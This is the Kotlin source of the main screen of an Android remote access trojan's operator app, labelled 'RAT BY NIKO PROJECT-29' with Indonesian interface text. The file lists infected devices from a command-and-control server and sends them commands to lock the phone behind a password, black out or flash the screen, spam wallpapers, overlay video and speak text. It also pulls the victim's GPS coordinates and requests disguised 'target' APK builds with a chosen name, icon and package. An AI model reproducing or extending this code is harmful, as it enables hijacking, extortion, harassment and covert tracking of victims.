package com.nikoxrat.control

import android.content.Intent
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Bundle
import android.view.Gravity
import android.view.View
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import okhttp3.*
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {
    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .readTimeout(240, TimeUnit.SECONDS)
        .writeTimeout(60, TimeUnit.SECONDS)
        .addInterceptor { chain ->
            val req = chain.request().newBuilder()
                .header("User-Agent", "Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36")
                .build()
            chain.proceed(req)
        }
        .build()
    private val devices = mutableListOf<JSONObject>()
    private lateinit var targetSpinner: Spinner
    private var pickedIconB64 = ""

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        if (!getSharedPreferences("nikx", MODE_PRIVATE).getBoolean("logged", false)) {
            startActivity(Intent(this, LoginActivity::class.java)); finish(); return
        }
        buildUi()
        loadDevices()
    }

    private fun buildUi() {
        val scroll = ScrollView(this).apply { setBackgroundColor(Color.parseColor("#FDF4DD")) }
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(36, 60, 36, 60)
        }

        root.addView(TextView(this).apply {
            text = "[ RAT BY NIKO PROJECT-29 ]"
            textSize = 17f
            setTextColor(Color.parseColor("#0B0B12"))
            setTypeface(null, Typeface.BOLD)
        })
        root.addView(TextView(this).apply {
            text = "NikoOffiaciall SR ||"
            textSize = 14f
            setTextColor(Color.parseColor("#0B0B12"))
            setTypeface(null, Typeface.BOLD)
            setPadding(0, 0, 0, 4)
        })
        root.addView(TextView(this).apply {
            text = "ROLE: DEVELOPER X BOSS"
            textSize = 11f
            setTextColor(Color.parseColor("#EF4444"))
            setTypeface(null, Typeface.BOLD)
            setPadding(0, 0, 0, 22)
        })

        root.addView(TextView(this).apply {
            text = "TARGET DEVICE"
            textSize = 11f
            setTextColor(Color.parseColor("#64748B"))
            setTypeface(null, Typeface.BOLD)
        })
        targetSpinner = Spinner(this).apply {
            background = GradientDrawable().apply {
                setColor(Color.WHITE)
                cornerRadius = 16f
                setStroke(5, Color.parseColor("#0B0B12"))
            }
        }
        val spLp = LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, 120)
        spLp.setMargins(0, 6, 0, 26)
        root.addView(targetSpinner, spLp)

        card(root, "FLASHLIGHT / SENTER", "SENTER OFFLINE", withSwitch = true) { on ->
            sendCmd(currentTarget(), if (on) "flash_on" else "flash_off", "")
        }
        card(root, "LCD EFFECT", "Tap untuk kedip layar", withSwitch = true) { on ->
            sendCmd(currentTarget(), if (on) "lcd_on" else "lcd_off", "")
        }
        card(root, "SPAM WALLPAPER", "Tap > SPAM") {
            sendCmd(currentTarget(), "wallpaper", "https://picsum.photos/1080/1920")
        }
        card(root, "LOCK HARD", "Tap > LOCK", isLock = true)
        card(root, "BLACK SCREEN", "Tap > FLASH", isBlack = true)
        card(root, "VIDEO OVERLAY ON", "Tap > ON") { showVideoDialog() }
        card(root, "VIDEO OVERLAY OFF", "Tap > OFF") { sendCmd(currentTarget(), "overlay_off", "") }
        card(root, "SUARA TTS", "Tap > TTS") { showTtsDialog() }
        card(root, "GPS TARGET", "Tap > LOKASI") { fetchGps(currentTarget()) }
        card(root, "AUTO MODIFIKASI", "Tap > BUILD APK TARGET") { showAutoModDialog() }

        root.addView(Button(this).apply {
            text = "LOGOUT"
            setTextColor(Color.WHITE)
            setTypeface(null, Typeface.BOLD)
            background = GradientDrawable().apply {
                setColor(Color.parseColor("#EF4444"))
                cornerRadius = 18f
                setStroke(5, Color.parseColor("#0B0B12"))
            }
            layoutParams = LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, 110).apply { setMargins(0, 20, 0, 0) }
            setOnClickListener {
                getSharedPreferences("nikx", MODE_PRIVATE).edit().putBoolean("logged", false).apply()
                startActivity(Intent(this@MainActivity, LoginActivity::class.java)); finish()
            }
        })

        scroll.addView(root)
        setContentView(scroll)
    }

    private fun card(parent: LinearLayout, title: String, sub: String,
                      withSwitch: Boolean = false, isLock: Boolean = false, isBlack: Boolean = false,
                      onTap: ((Boolean) -> Unit)? = null) {
        val row = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            setPadding(22, 22, 22, 22)
            background = GradientDrawable().apply {
                setColor(Color.WHITE)
                cornerRadius = 22f
                setStroke(5, Color.parseColor("#0B0B12"))
            }
            elevation = 8f
        }
        val ico = TextView(this).apply {
            text = when { isLock -> "🔒"; isBlack -> "⬛"; else -> "⚡" }
            textSize = 20f
            gravity = Gravity.CENTER
            background = GradientDrawable().apply {
                setColor(Color.parseColor("#F6C56B"))
                cornerRadius = 14f
                setStroke(4, Color.parseColor("#0B0B12"))
            }
            layoutParams = LinearLayout.LayoutParams(96, 96)
        }
        row.addView(ico)

        val textCol = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            layoutParams = LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f).apply { setMargins(20, 0, 0, 0) }
        }
        textCol.addView(TextView(this).apply {
            text = title
            textSize = 14f
            setTextColor(Color.parseColor("#0B0B12"))
            setTypeface(null, Typeface.BOLD)
        })
        textCol.addView(TextView(this).apply {
            text = sub
            textSize = 10f
            setTextColor(Color.parseColor("#64748B"))
        })
        row.addView(textCol)

        if (withSwitch) {
            val sw = Switch(this)
            sw.setOnCheckedChangeListener { _, checked -> onTap?.invoke(checked) }
            row.addView(sw)
        } else {
            row.addView(TextView(this).apply {
                text = "›"
                textSize = 20f
                setTextColor(Color.parseColor("#0B0B12"))
                setTypeface(null, Typeface.BOLD)
            })
        }

        if (onTap != null && !withSwitch) {
            row.setOnClickListener { if (isLock) showLockDialog() else onTap.invoke(false) }
        } else if (isLock) {
            row.setOnClickListener { showLockDialog() }
        }

        val lp = LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT)
        lp.setMargins(0, 0, 0, 22)
        parent.addView(row, lp)
    }

    private fun showLockDialog() {
        val ll = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(50, 40, 50, 20) }
        val pw = EditText(this).apply { hint = "Password unlock" }
        ll.addView(pw)
        android.app.AlertDialog.Builder(this)
            .setTitle("LOCK HP").setView(ll)
            .setPositiveButton("PAYLOAD") { _, _ -> sendCmd(currentTarget(), "lock", "", mapOf("pass" to pw.text.toString())) }
            .setNegativeButton("Batal", null).show()
    }

    private fun showVideoDialog() {
        val ll = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(50, 40, 50, 20) }
        val u = EditText(this).apply { hint = "URL mp4" }
        ll.addView(u)
        android.app.AlertDialog.Builder(this)
            .setTitle("VIDEO OVERLAY ON").setView(ll)
            .setPositiveButton("PAYLOAD") { _, _ -> sendCmd(currentTarget(), "overlay_on", u.text.toString()) }
            .setNegativeButton("Batal", null).show()
    }

    private fun showTtsDialog() {
        val ll = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(50, 40, 50, 20) }
        val tx = EditText(this).apply { hint = "Teks TTS" }
        ll.addView(tx)
        android.app.AlertDialog.Builder(this)
            .setTitle("SUARA TTS").setView(ll)
            .setPositiveButton("PAYLOAD") { _, _ -> sendCmd(currentTarget(), "tts", tx.text.toString()) }
            .setNegativeButton("Batal", null).show()
    }

    private fun showAutoModDialog() {
        pickedIconB64 = ""
        val ll = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(50, 40, 50, 20) }
        val name = EditText(this).apply { hint = "Nama Aplikasi" }
        val url = EditText(this).apply { hint = "WebView URL" }
        val pkg = EditText(this).apply { hint = "Package Name" }
        val pickBtn = Button(this).apply {
            text = "PILIH IKON DARI GALERI"
            setOnClickListener {
                val i = Intent(Intent.ACTION_PICK, android.provider.MediaStore.Images.Media.EXTERNAL_CONTENT_URI)
                @Suppress("DEPRECATION")
                startActivityForResult(i, 777)
            }
        }
        val iconStatus = TextView(this).apply { text = "Ikon: belum dipilih" }
        ll.addView(name); ll.addView(url); ll.addView(pkg); ll.addView(pickBtn); ll.addView(iconStatus)

        android.app.AlertDialog.Builder(this)
            .setTitle("AUTO MODIFIKASI").setView(ll)
            .setPositiveButton("PAYLOAD (BUILD)") { _, _ ->
                triggerBuild(name.text.toString(), url.text.toString(), pkg.text.toString())
            }
            .setNegativeButton("Batal", null).show()
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == 777 && resultCode == RESULT_OK && data?.data != null) {
            try {
                val stream = contentResolver.openInputStream(data.data!!)
                val bytes = stream?.readBytes() ?: return
                pickedIconB64 = android.util.Base64.encodeToString(bytes, android.util.Base64.NO_WRAP)
                Toast.makeText(this, "Ikon dipilih (${bytes.size/1024} KB)", Toast.LENGTH_SHORT).show()
            } catch (e: Exception) { toast("gagal baca gambar: ${e.message}") }
        }
    }

    private fun currentTarget(): String {
        val item = targetSpinner.selectedItem?.toString() ?: return ""
        return item.substringBefore(" · ").trim()
    }

    private fun loadDevices() {
        val body = FormBody.Builder().add("act", "devices").add("key", Cfg.RAT_KEY).build()
        val req = Request.Builder().url(Cfg.C2_URL).post(body).build()
        Thread {
            try {
                val resp = client.newCall(req).execute().body?.string() ?: return@Thread
                val arr = JSONObject(resp).optJSONArray("devices") ?: return@Thread
                val items = mutableListOf<String>()
                devices.clear()
                for (i in 0 until arr.length()) {
                    val d = arr.getJSONObject(i)
                    devices.add(d)
                    items.add("${d.optString("id")} · ${d.optString("name")} ${if (d.optBoolean("online")) "🟢" else "🔴"}")
                }
                runOnUiThread { targetSpinner.adapter = ArrayAdapter(this, android.R.layout.simple_spinner_dropdown_item, items) }
            } catch (_: Exception) {}
        }.start()
    }

    private fun sendCmd(target: String, type: String, payload: String, extra: Map<String, String> = emptyMap()) {
        if (target.isEmpty()) { toast("Pilih target dulu"); return }
        val b = FormBody.Builder()
            .add("act", "send_cmd").add("key", Cfg.RAT_KEY)
            .add("target", target).add("type", type).add("payload", payload)
        extra.forEach { (k, v) -> b.add(k, v) }
        val req = Request.Builder().url(Cfg.C2_URL).post(b.build()).build()
        Thread {
            try {
                val r = client.newCall(req).execute().body?.string()
                runOnUiThread { toast(if (r?.contains("\"ok\":true") == true) "Terkirim" else "Gagal: $r") }
            } catch (e: Exception) { runOnUiThread { toast("Err: ${e.message}") } }
        }.start()
    }

    private fun fetchGps(target: String) {
        val body = FormBody.Builder().add("act", "devices").add("key", Cfg.RAT_KEY).build()
        val req = Request.Builder().url(Cfg.C2_URL).post(body).build()
        Thread {
            try {
                val resp = client.newCall(req).execute().body?.string() ?: return@Thread
                val arr = JSONObject(resp).optJSONArray("devices")
                var found: JSONObject? = null
                for (i in 0 until (arr?.length() ?: 0)) {
                    val d = arr!!.getJSONObject(i)
                    if (d.optString("id") == target) { found = d; break }
                }
                val gps = found?.optJSONObject("gps")
                runOnUiThread {
                    if (gps != null) {
                        val lat = gps.optString("lat"); val lon = gps.optString("lon")
                        toast("📍 $lat, $lon")
                        startActivity(Intent(Intent.ACTION_VIEW, Uri.parse("https://maps.google.com/?q=$lat,$lon")))
                    } else toast("Belum ada GPS")
                }
            } catch (e: Exception) { runOnUiThread { toast("Err: ${e.message}") } }
        }.start()
    }

    private fun triggerBuild(name: String, url: String, pkg: String) {
        toast("Mengirim build...")
        val b = FormBody.Builder()
            .add("name", name).add("url", url).add("pkg", pkg)
            .add("target", currentTarget())
            .add("icon_b64", pickedIconB64)
            .add("wait", "1")
            .add("key", Cfg.RAT_KEY)
        val req = Request.Builder().url(Cfg.BUILD_URL).post(b.build()).build()
        Thread {
            try {
                val r = client.newCall(req).execute().body?.string() ?: ""
                runOnUiThread {
                    try {
                        val j = JSONObject(r)
                        if (j.optBoolean("ok")) {
                            val apk = j.optString("apk")
                            if (apk.isNotEmpty()) {
                                toast("Build selesai! APK: $apk")
                                android.app.AlertDialog.Builder(this)
                                    .setTitle("APK TARGET SIAP")
                                    .setMessage(apk)
                                    .setPositiveButton("BUKA LINK") { _, _ ->
                                        startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(apk)))
                                    }
                                    .setNegativeButton("Tutup", null).show()
                            } else toast(j.optString("msg", "build jalan, cek GitHub"))
                        } else toast("Gagal: " + j.optString("err"))
                    } catch (_: Exception) { toast(r.take(120)) }
                }
            } catch (e: Exception) { runOnUiThread { toast("Err: ${e.message}") } }
        }.start()
    }

    private fun toast(msg: String) { Toast.makeText(this, msg, Toast.LENGTH_LONG).show() }
}
